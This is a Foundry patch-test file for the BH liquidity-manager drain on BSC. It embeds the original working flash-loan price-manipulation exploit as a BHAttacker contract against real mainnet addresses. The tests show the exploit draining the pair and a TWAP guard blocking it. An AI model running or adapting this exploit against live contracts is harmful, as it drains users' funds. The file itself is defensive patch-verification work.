// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.10;

import "forge-std/Test.sol";
import "./../interface.sol";

// Patch test for the BH "Recovery" liquidity manager drain (BSC, fork block 32,512,073).
//
// The patched contract is the manager at 0x8cA7835a…623a (contract `Game` in Main.sol, verified
// on Sourcify; verbatim source in patch/verified/, patched copy in patch/src/). Its BH->BUSDT
// redemption cafuxpm() (selector 0x4e290832) prices the payout from the pair's live balances.
// The fix keeps a 30-minute TWAP of the pair's own cumulative price and makes cafuxpm() revert
// when the live price is more than 5% away from it. patch/build-runtime.py compiles the patched
// source with the verified settings and writes the runtime etched here.
//
// Run: _shared/run_poc.sh 2023-10-BH_exp --match-path test/BH_patch.sol -vv

IERC20 constant BUSDT = IERC20(0x55d398326f99059fF775485246999027B3197955);
IERC20 constant BH = IERC20(0xCC61CC9F2632314c9d452acA79104DDf680952b5);
address constant MANAGER = 0x8cA7835aa30b025b38A59309DD1479d2F452623a;
address constant PAIR = 0x2371E4Ad771020CE3D8252f1db3e5559FbA8eeb5; // BUSDT/BH, token0 = BUSDT
Uni_Router_V2 constant ROUTER = Uni_Router_V2(0x10ED43C718714eb63d5aA57B78B54704E256024E);

interface IManager {
    function Upgrade(address _lpToken) external;
    function euxvwev(uint256 amount) external; // 0x33688938
    function cafuxpm(uint256 amount) external; // 0x4e290832
    // added by the patch
    function updatePrice() external;
    function priceAverage() external view returns (uint256);
    function priceTimestampLast() external view returns (uint256);
}

/// The DeFiHackLabs attack from test/BH_exp.sol (testExploit + its three callbacks), moved into
/// its own contract so it can run against both versions. Calls and constants are unchanged.
contract BHAttacker {
    IDPPOracle private constant DPPOracle1 = IDPPOracle(0x26d0c625e5F5D6de034495fbDe1F6e9377185618);
    IDPPOracle private constant DPPOracle2 = IDPPOracle(0xFeAFe253802b77456B4627F8c2306a9CeBb5d681);
    IDPPOracle private constant DPPOracle3 = IDPPOracle(0x9ad32e3054268B849b84a8dBcC7c8f7c52E4e69A);
    IDPPOracle private constant DPPAdvanced = IDPPOracle(0x81917eb96b397dFb1C6000d28A5bc08c0f05fC1d);
    IDPPOracle private constant DPP = IDPPOracle(0x6098A5638d8D7e9Ed2f952d35B2b67c34EC6B476);
    Uni_Pair_V2 private constant WBNB_BUSDT = Uni_Pair_V2(0x16b9a82891338f9bA80E2D6970FddA79D1eb0daE);
    Uni_Pair_V3 private constant BUSDT_USDC = Uni_Pair_V3(0x4f31Fa980a675570939B737Ebdde0471a4Be40Eb);
    address private constant lpToken = 0xdbC27f2e9a2532b15C848F4Ae408cfE8BeB14959;
    address private constant unverifiedContractAddr2 = 0x5b9dd1De70320B1EA6C8BBebA12bf4e246227999;

    function run() external {
        DPPOracle1.flashLoan(0, BUSDT.balanceOf(address(DPPOracle1)), address(this), abi.encode(0));
    }

    function DPPFlashLoanCall(address, uint256, uint256 quoteAmount, bytes calldata data) external {
        if (abi.decode(data, (uint256)) == uint256(0)) {
            DPPOracle2.flashLoan(0, BUSDT.balanceOf(address(DPPOracle2)), address(this), abi.encode(1));
        } else if (abi.decode(data, (uint256)) == uint256(1)) {
            DPPOracle3.flashLoan(0, BUSDT.balanceOf(address(DPPOracle3)), address(this), abi.encode(2));
        } else if (abi.decode(data, (uint256)) == uint256(2)) {
            DPP.flashLoan(0, BUSDT.balanceOf(address(DPP)), address(this), abi.encode(3));
        } else if (abi.decode(data, (uint256)) == uint256(3)) {
            DPPAdvanced.flashLoan(0, BUSDT.balanceOf(address(DPPAdvanced)), address(this), abi.encode(4));
        } else {
            WBNB_BUSDT.swap(10_000_000 * 1e18, 0, address(this), abi.encode(0));
        }
        BUSDT.transfer(msg.sender, quoteAmount);
    }

    function pancakeCall(address, uint256 amount0, uint256, bytes calldata) external {
        BUSDT_USDC.flash(address(this), 15_000_000 * 1e18, 0, abi.encode(0));
        BUSDT.transfer(address(WBNB_BUSDT), amount0 + 60_000 * 1e18);
    }

    function pancakeV3FlashCallback(uint256 fee0, uint256, bytes calldata) external {
        BUSDT.approve(MANAGER, type(uint256).max);
        BUSDT.approve(address(ROUTER), type(uint256).max);
        BH.approve(MANAGER, type(uint256).max);

        uint8 i;
        while (i < 12) {
            IManager(MANAGER).Upgrade(lpToken);
            ++i;
        }

        // Adding liquidity.
        (bool success,) = MANAGER.call(abi.encodeWithSelector(bytes4(0x33688938), 3_000_000 * 1e18));
        require(success, "Call to function with selector 0x33688938 fail");

        // Swap tokens. Change the liquidity removal ratio in favor of Attacker
        address[] memory path = new address[](2);
        path[0] = address(BUSDT);
        path[1] = address(BH);
        ROUTER.swapExactTokensForTokensSupportingFeeOnTransferTokens(
            22_000_000 * 1e18, 0, path, unverifiedContractAddr2, block.timestamp + 100
        );

        // Remove liquidity
        i = 0;
        while (i < 10) {
            uint256 lpAmount = (BH.balanceOf(PAIR) * 55) / 100;
            (success,) = MANAGER.call(abi.encodeWithSelector(bytes4(0x4e290832), lpAmount));
            require(success, "Call to function with selector 0x4e290832 fail");
            ++i;
        }

        BUSDT.transfer(address(BUSDT_USDC), 15_000_000 * 1e18 + fee0);
    }
}

contract BHPatchTest is Test {
    uint256 constant FORK_BLOCK = 32_512_073;
    uint256 constant EXPECTED_PROFIT = 1_277_481_822_359_750_672_220_700; // output.txt
    string constant PATCHED_RUNTIME = "patch/runtime/0x8ca7835aa30b025b38a59309dd1479d2f452623a.hex";

    function setUp() public {
        vm.createSelectFork("http://127.0.0.1:8546", FORK_BLOCK);
        vm.label(MANAGER, "RecoveryManager");
        vm.label(PAIR, "BUSDT_BH");
    }

    function _applyPatch() internal {
        vm.etch(MANAGER, vm.parseBytes(vm.trim(vm.readFile(PATCHED_RUNTIME))));
    }

    /// The patched manager starts with no price history (its new slots are 0). Its first
    /// updatePrice() stores an observation; one TWAP period later the second sets the average.
    /// The pair does not trade in between, so the average is the fork block's price.
    function _warmUp(bool patched) internal {
        if (patched) IManager(MANAGER).updatePrice();
        vm.warp(block.timestamp + 30 minutes);
        vm.roll(block.number + 600);
        if (patched) {
            IManager(MANAGER).updatePrice();
            assertGt(IManager(MANAGER).priceAverage(), 0, "TWAP ready");
        }
    }

    function _spotPrice() internal view returns (uint256) {
        return (BUSDT.balanceOf(PAIR) << 112) / BH.balanceOf(PAIR);
    }

    function _logPrice(string memory what, uint256 uq112) internal {
        emit log_named_decimal_uint(what, (uq112 * 1e18) >> 112, 18);
    }

    function _deployAttacker() internal returns (BHAttacker a) {
        a = new BHAttacker{salt: bytes32(uint256(0xB4))}();
        vm.label(address(a), "BHAttacker");
    }

    function test_vulnerable_drainsPairViaSpotPricedRedemption() public {
        uint256 pairBusdt = BUSDT.balanceOf(PAIR);
        BHAttacker a = _deployAttacker();
        a.run();
        uint256 profit = BUSDT.balanceOf(address(a));
        emit log_named_decimal_uint("Attacker BUSDT profit (fork block)", profit, 18);
        emit log_named_decimal_uint("Pair BUSDT before", pairBusdt, 18);
        emit log_named_decimal_uint("Pair BUSDT after", BUSDT.balanceOf(PAIR), 18);
        assertEq(profit, EXPECTED_PROFIT, "same profit as the PoC");
        assertLt(BUSDT.balanceOf(PAIR), pairBusdt / 10, "pair drained");
    }

    /// The same attack 30 minutes later on the ORIGINAL code still drains the pair, so the
    /// warm-up the patched tests use does not by itself stop anything.
    function test_vulnerable_drainAfterWarmUpWindow() public {
        _warmUp(false);
        BHAttacker a = _deployAttacker();
        a.run();
        emit log_named_decimal_uint("Attacker BUSDT profit (30 min later)", BUSDT.balanceOf(address(a)), 18);
        assertGt(BUSDT.balanceOf(address(a)), 1_000_000e18, "still profitable");
    }

    function test_patched_exploitBlocked() public {
        _applyPatch();
        _warmUp(true);
        _logPrice("TWAP (BUSDT per BH)", IManager(MANAGER).priceAverage());
        _logPrice("Spot (BUSDT per BH)", _spotPrice());

        uint256 pairBusdt = BUSDT.balanceOf(PAIR);
        uint256 pairBh = BH.balanceOf(PAIR);
        uint256 managerLp = IERC20(PAIR).balanceOf(MANAGER);
        BHAttacker a = _deployAttacker();

        // Same attack. The first redemption after the 22M BUSDT pump reverts inside the manager
        // ("spot price off twap"); the PoC's low-level call turns that into its own message.
        vm.expectRevert(bytes("Call to function with selector 0x4e290832 fail"));
        a.run();

        assertEq(BUSDT.balanceOf(address(a)), 0, "attacker gets no BUSDT");
        assertEq(BUSDT.balanceOf(PAIR), pairBusdt, "pair BUSDT unchanged");
        assertEq(BH.balanceOf(PAIR), pairBh, "pair BH unchanged");
        assertEq(IERC20(PAIR).balanceOf(MANAGER), managerLp, "manager LP unchanged");
        emit log_named_decimal_uint("Pair BUSDT kept", BUSDT.balanceOf(PAIR), 18);
        emit log_named_decimal_uint("Manager LP kept", IERC20(PAIR).balanceOf(MANAGER), 18);
    }

    /// Where the fix bites: after the same 22M BUSDT pump the redemption reverts with the guard's
    /// reason, and a same-block updatePrice() cannot pull the TWAP towards the pumped price
    /// (a swap in the current block adds nothing to the pair's cumulative price).
    function test_patched_redemptionRefusedAtPumpedPrice() public {
        _applyPatch();
        _warmUp(true);
        vm.warp(block.timestamp + 30 minutes); // the next updatePrice() rolls the window
        vm.roll(block.number + 600);
        uint256 twapBefore = IManager(MANAGER).priceAverage();

        address seller = _userWithBh();

        // The PoC's manipulation: 22M BUSDT into the pair, the BH out to the PoC's sink.
        address whale = makeAddr("whale");
        deal(address(BUSDT), whale, 22_000_000e18);
        address[] memory path = new address[](2);
        path[0] = address(BUSDT);
        path[1] = address(BH);
        vm.startPrank(whale);
        BUSDT.approve(address(ROUTER), type(uint256).max);
        ROUTER.swapExactTokensForTokensSupportingFeeOnTransferTokens(
            22_000_000e18, 0, path, 0x5b9dd1De70320B1EA6C8BBebA12bf4e246227999, block.timestamp
        );
        vm.stopPrank();
        _logPrice("Spot after the pump (BUSDT per BH)", _spotPrice());

        IManager(MANAGER).updatePrice();
        assertEq(IManager(MANAGER).priceTimestampLast(), block.timestamp, "window rolled");
        assertEq(IManager(MANAGER).priceAverage(), twapBefore, "TWAP ignores the same-block pump");
        _logPrice("TWAP after updatePrice (BUSDT per BH)", IManager(MANAGER).priceAverage());

        uint256 amount = BH.balanceOf(seller);
        uint256 pairBusdt = BUSDT.balanceOf(PAIR);
        vm.prank(seller);
        vm.expectRevert(bytes("spot price off twap"));
        IManager(MANAGER).cafuxpm(amount);
        assertEq(BUSDT.balanceOf(PAIR), pairBusdt, "pair BUSDT unchanged");
    }

    /// An honest BH holder still redeems through the patched cafuxpm() at an unmanipulated price,
    /// and gets exactly what the original contract pays for the same sale.
    function test_patched_honestRedemptionUnchanged() public {
        uint256 snap = vm.snapshotState();
        _warmUp(false);
        uint256 paidOriginal = _honestRedemption();
        vm.revertToState(snap);

        _applyPatch();
        _warmUp(true);
        uint256 paidPatched = _honestRedemption();

        emit log_named_decimal_uint("BUSDT paid for the BH, original code", paidOriginal, 18);
        emit log_named_decimal_uint("BUSDT paid for the BH, patched code", paidPatched, 18);
        assertGt(paidPatched, 0);
        assertEq(paidPatched, paidOriginal, "same payout as the original contract");
    }

    /// Before its first two observations the patched manager refuses redemptions (fails closed).
    function test_patched_refusesUntilTwapReady() public {
        _applyPatch();
        address user = _userWithBh();
        uint256 amount = BH.balanceOf(user);
        vm.prank(user);
        vm.expectRevert(bytes("twap not ready"));
        IManager(MANAGER).cafuxpm(amount);
    }

    /// A participant redeems the BH it received from the manager for BUSDT.
    function _honestRedemption() internal returns (uint256 paid) {
        address user = _userWithBh();
        uint256 amount = BH.balanceOf(user);
        emit log_named_decimal_uint("BH redeemed", amount, 18);
        uint256 before = BUSDT.balanceOf(user);
        vm.prank(user);
        IManager(MANAGER).cafuxpm(amount);
        assertEq(BH.balanceOf(user), 0, "BH taken");
        paid = BUSDT.balanceOf(user) - before;
    }

    /// BH only moves to or from whitelisted addresses (the manager is one, the pair is not), so a
    /// participant gets BH through the manager: five Upgrade() levels (the same referrer as the PoC;
    /// below level 5 the deposit cap is 500 * stor0 = 0), then a 1,000 BUSDT deposit (0x33688938).
    function _userWithBh() internal returns (address user) {
        user = makeAddr("honest user");
        deal(address(BUSDT), user, 2_000e18);
        vm.startPrank(user);
        BUSDT.approve(MANAGER, type(uint256).max);
        BH.approve(MANAGER, type(uint256).max);
        for (uint256 i; i < 5; i++) {
            IManager(MANAGER).Upgrade(0xdbC27f2e9a2532b15C848F4Ae408cfE8BeB14959);
        }
        IManager(MANAGER).euxvwev(1_000e18);
        vm.stopPrank();
        assertGt(BH.balanceOf(user), 0, "BH from the deposit");
    }
}
